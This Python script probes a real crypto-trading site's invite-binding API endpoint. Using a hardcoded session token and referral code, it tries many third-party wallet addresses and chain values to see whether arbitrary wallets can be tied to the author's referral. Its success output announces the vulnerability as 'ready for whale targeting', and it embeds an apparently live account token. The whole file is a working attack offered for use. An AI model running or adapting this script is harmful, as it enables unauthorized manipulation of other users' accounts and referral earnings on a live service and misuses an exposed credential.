#!/usr/bin/env python3
"""
Test with validated BSC addresses that definitely exist
"""
import asyncio
import aiohttp


class GmgnValidatedTest:
    def __init__(self):
        self.account_a_token = 'eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImVkNDZmMThiLTIwOTItNDc5OC1hNzNjLTFiZjQ5NTU3MzJkMCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MzI5MDAsImlhdCI6MTc4MzYzMTEwMCwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiI3NTRmZDEzZS1iNTUzLTQ1OGEtYTY5ZC01OWZjYzVmZTdhNDQiLCJuYmYiOjE3ODM2MzExMDAsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.N2qAq1bP0BGzyXzFq-kw3MuQRLuzS7wx0Nvn_8o4Mc6HyJm5oE5YVnksqwKNiSG2lgaoopJw7YGqg_MQKnsNWg'
        self.base_url = "https://gmgn.ai"
        self.referral_code = "WFgLmx3u"

    def create_headers(self, token):
        return {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Content-Type': 'application/json',
            'Authorization': f'Bearer {token}',
            'Origin': 'https://gmgn.ai',
            'Referer': 'https://gmgn.ai/',
        }

    async def test_various_formats(self):
        """Test different address formats and approaches"""
        print("🧪 TESTING VARIOUS ADDRESS FORMATS")
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        # Real BSC addresses with different characteristics
        test_addresses = [
            # Major protocol addresses
            "0x10ed43c718714eb63d5aa57b78b54704e256024e", # PancakeSwap Router (lowercase)
            "0x10ED43C718714eb63d5aA57B78B54704E256024E", # PancakeSwap Router (mixed case)
            "0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56", # BUSD
            "0x55d398326f99059fF775485246999027B3197955", # USDT
            
            # Ethereum mainnet addresses (to see if chain matters)
            "0xA0b86a33E6411965E6bf2960589D1a7050aA4b90", # Ethereum address
            
            # Common test addresses
            "0x0000000000000000000000000000000000000000", # Zero address
            "0x000000000000000000000000000000000000dead", # Dead address
            "0x0000000000000000000000000000000000000001", # Test address 1
        ]
        
        try:
            for i, address in enumerate(test_addresses):
                print(f"\n[{i+1}/{len(test_addresses)}] Testing: {address}")
                
                payload = {
                    "chain": "bsc",
                    "from_address": address,
                    "invite_code": self.referral_code
                }
                
                url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
                async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                    response_text = await resp.text()
                    
                    print(f"   Status: {resp.status}")
                    print(f"   Response: {response_text}")
                    
                    # Analyze the response
                    if resp.status == 200:
                        if any(keyword in response_text.lower() for keyword in ['success', '"code":0', 'bind', 'ok']):
                            print(f"   🎉 SUCCESS! Address binding worked!")
                            return address
                        else:
                            print(f"   ⚠️ 200 OK but may have failed: {response_text}")
                    elif resp.status == 500:
                        print(f"   🔍 500 Internal Error - backend processing")
                    elif resp.status == 400:
                        print(f"   ❌ 400 Bad Request - invalid format")
                    elif resp.status == 403:
                        print(f"   🛡️ 403 Forbidden - WAF or auth issue")
                    else:
                        print(f"   ❓ Unexpected status: {resp.status}")
                        
                # Rate limiting
                await asyncio.sleep(1)
                
        finally:
            await session.close()
            
        return None

    async def test_different_chains(self):
        """Test different blockchain chains"""
        print("\n⛓️ TESTING DIFFERENT CHAINS")
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        # Test different chain values
        chains_to_test = [
            "bsc",
            "BSC", 
            "ethereum",
            "eth",
            "polygon",
            "avalanche",
            "arbitrum"
        ]
        
        test_address = "0x10ED43C718714eb63d5aA57B78B54704E256024E"
        
        try:
            for chain in chains_to_test:
                print(f"\n   Testing chain: {chain}")
                
                payload = {
                    "chain": chain,
                    "from_address": test_address,
                    "invite_code": self.referral_code
                }
                
                url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
                async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                    response_text = await resp.text()
                    
                    print(f"      Status: {resp.status} | Response: {response_text[:100]}...")
                    
                    if resp.status == 200 and 'success' in response_text.lower():
                        print(f"      🎉 Chain {chain} works!")
                        return chain
                        
        finally:
            await session.close()
            
        return None


async def main():
    print("🔬 gmgn.ai VALIDATED ADDRESS TESTING")
    print("=" * 80)
    print("🎯 Testing with known valid BSC addresses")
    print("=" * 80)
    
    tester = GmgnValidatedTest()
    
    # Test various address formats
    successful_address = await tester.test_various_formats()
    
    if successful_address:
        print(f"\n🎉 SUCCESSFUL ADDRESS FOUND: {successful_address}")
        print(f"🚨 VULNERABILITY CONFIRMED!")
        print(f"💰 Address binding works - ready for whale targeting!")
    else:
        print(f"\n🔍 Testing different chain parameters...")
        successful_chain = await tester.test_different_chains()
        
        if successful_chain:
            print(f"\n🎉 WORKING CHAIN FOUND: {successful_chain}")
            print(f"🚨 VULNERABILITY CONFIRMED!")
        else:
            print(f"\n🤔 All tests show similar patterns - may need account setup")


if __name__ == "__main__":
    asyncio.run(main())